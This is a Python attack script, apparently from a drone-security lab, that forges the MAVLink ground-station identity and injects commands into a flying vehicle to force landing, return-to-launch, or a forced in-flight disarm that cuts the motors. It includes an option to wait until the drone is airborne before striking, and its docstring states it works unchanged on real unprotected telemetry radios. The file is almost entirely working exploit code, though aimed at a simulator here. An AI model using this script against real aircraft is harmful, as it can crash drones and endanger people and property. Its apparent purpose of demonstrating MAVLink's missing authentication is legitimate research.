#!/usr/bin/env python3
"""Attack 2 - Command injection (spoofing the trusted operator).

Threat: integrity / authenticity. MAVLink messages carry a source system id but
nothing proves it. The attacker simply *claims* to be the ground station
(sysid 255 / compid 190) and sends a COMMAND_LONG. The autopilot has no way to
tell the forged command from a real one, so it obeys.

What we send: a single high-impact command, mid-flight, as the GCS -
  * land    -> MAV_CMD_DO_SET_MODE to LAND (custom mode 9): the drone descends now
  * rtl     -> MAV_CMD_DO_SET_MODE to RTL  (custom mode 6)
  * disarm  -> MAV_CMD_COMPONENT_ARM_DISARM, force flag 21196: cuts the motors

Proof of effect: we read the vehicle's COMMAND_ACK (ACCEPTED) and then watch its
HEARTBEATs flip to the mode we forced (or go DISARMED). The whole exchange is on
the shared link, so the sniffer records it into the pcap.

Run inside the attacker container (it is on linknet and can reach mcast:).
On a real, unprotected SiK/telemetry radio this is identical: any transmitter in
range can inject the same frame.
"""
import argparse
import sys
import time

from pymavlink import mavutil

M = mavutil.mavlink
VEHICLE = 1
COPTER_MODES = {0: "STABILIZE", 3: "AUTO", 4: "GUIDED", 5: "LOITER", 6: "RTL", 9: "LAND"}
MODE_NUM = {v: k for k, v in COPTER_MODES.items()}


def log(msg):
    print(f"[attack2 {time.strftime('%H:%M:%S')}] {msg}", flush=True)


class SpoofedGCS:
    """A MAVLink endpoint that forges the operator's identity (sysid 255/190)."""

    def __init__(self, conn="mcast:", sysid=255, compid=190):
        self.m = mavutil.mavlink_connection(conn, source_system=sysid,
                                            source_component=compid,
                                            dialect="ardupilotmega")
        self.sysid, self.compid = sysid, compid

    def heartbeat(self):
        self.m.mav.heartbeat_send(M.MAV_TYPE_GCS, M.MAV_AUTOPILOT_INVALID, 0, 0, 0)

    def recv(self, types=None, timeout=1.0):
        """One message from the vehicle (sysid 1), ignoring our own echo."""
        end = time.time() + timeout
        while time.time() < end:
            msg = self.m.recv_match(type=types, blocking=True,
                                    timeout=max(0.05, end - time.time()))
            if msg is None:
                return None
            if msg.get_srcSystem() == VEHICLE and msg.get_type() != "BAD_DATA":
                return msg
        return None

    def vehicle_state(self, timeout=3):
        """Latest (mode, armed) from the vehicle's heartbeat."""
        hb = self.recv("HEARTBEAT", timeout=timeout)
        if not hb:
            return None, None
        return (COPTER_MODES.get(hb.custom_mode, str(hb.custom_mode)),
                bool(hb.base_mode & M.MAV_MODE_FLAG_SAFETY_ARMED))

    def command(self, cmd, *params, timeout=4):
        """Send COMMAND_LONG as the GCS and wait for the vehicle's ACK."""
        p = list(params) + [0] * (7 - len(params))
        self.m.mav.command_long_send(VEHICLE, 1, cmd, 0, *p)
        end = time.time() + timeout
        while time.time() < end:
            ack = self.recv("COMMAND_ACK", timeout=end - time.time())
            if ack and ack.command == cmd:
                return ack.result
        return None


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--action", choices=["land", "rtl", "disarm"], default="land")
    ap.add_argument("--conn", default="mcast:")
    ap.add_argument("--wait-flying", action="store_true",
                    help="wait until the vehicle is armed and above 5 m before injecting")
    ap.add_argument("--settle", type=int, default=15,
                    help="seconds to watch the effect after injecting")
    a = ap.parse_args()

    g = SpoofedGCS(a.conn)
    g.heartbeat()
    log("joined the link as GCS sysid 255 / compid 190 (forged)")

    if not g.recv("HEARTBEAT", timeout=30):
        sys.exit("no vehicle heartbeat - is SITL up?")
    mode0, armed0 = g.vehicle_state()
    log(f"BEFORE: mode={mode0} armed={armed0}")

    if a.wait_flying:
        log("waiting for the vehicle to be airborne before injecting ...")
        end = time.time() + 180
        while time.time() < end:
            g.heartbeat()
            pos = g.recv("GLOBAL_POSITION_INT", timeout=1)
            _, armed = g.vehicle_state(timeout=1)
            if armed and pos and pos.relative_alt / 1000 > 5:
                log(f"vehicle airborne at {pos.relative_alt / 1000:.0f} m - striking now")
                break

    # ---- the injection ---------------------------------------------------- #
    if a.action in ("land", "rtl"):
        target = "LAND" if a.action == "land" else "RTL"
        log(f"INJECT: COMMAND_LONG DO_SET_MODE -> {target} (as the GCS)")
        res = g.command(M.MAV_CMD_DO_SET_MODE,
                        M.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED, MODE_NUM[target])
    else:  # disarm - force flag 21196 cuts motors even in the air
        log("INJECT: COMMAND_LONG COMPONENT_ARM_DISARM (disarm, FORCE) (as the GCS)")
        res = g.command(M.MAV_CMD_COMPONENT_ARM_DISARM, 0, 21196)

    acks = {0: "ACCEPTED", 1: "TEMP_REJECTED", 2: "DENIED", 3: "UNSUPPORTED",
            4: "FAILED", 5: "IN_PROGRESS"}
    log(f"vehicle COMMAND_ACK: {acks.get(res, res)}")

    # ---- prove the effect ------------------------------------------------- #
    log(f"watching the vehicle for {a.settle}s ...")
    end = time.time() + a.settle
    seen = set()
    while time.time() < end:
        g.heartbeat()
        mode, armed = g.vehicle_state(timeout=1)
        if mode is None:
            continue
        key = (mode, armed)
        if key not in seen:
            seen.add(key)
            log(f"  vehicle now: mode={mode} armed={armed}")

    mode1, armed1 = g.vehicle_state()
    log(f"AFTER:  mode={mode1} armed={armed1}")
    changed = (a.action == "disarm" and armed1 is False) or \
              (a.action in ("land", "rtl") and mode1 == a.action.upper())
    log("RESULT: " + ("SUCCESS - the drone obeyed the forged command"
                      if changed else "no observed change (check SITL state / timing)"))
    sys.exit(0 if changed else 2)


if __name__ == "__main__":
    main()
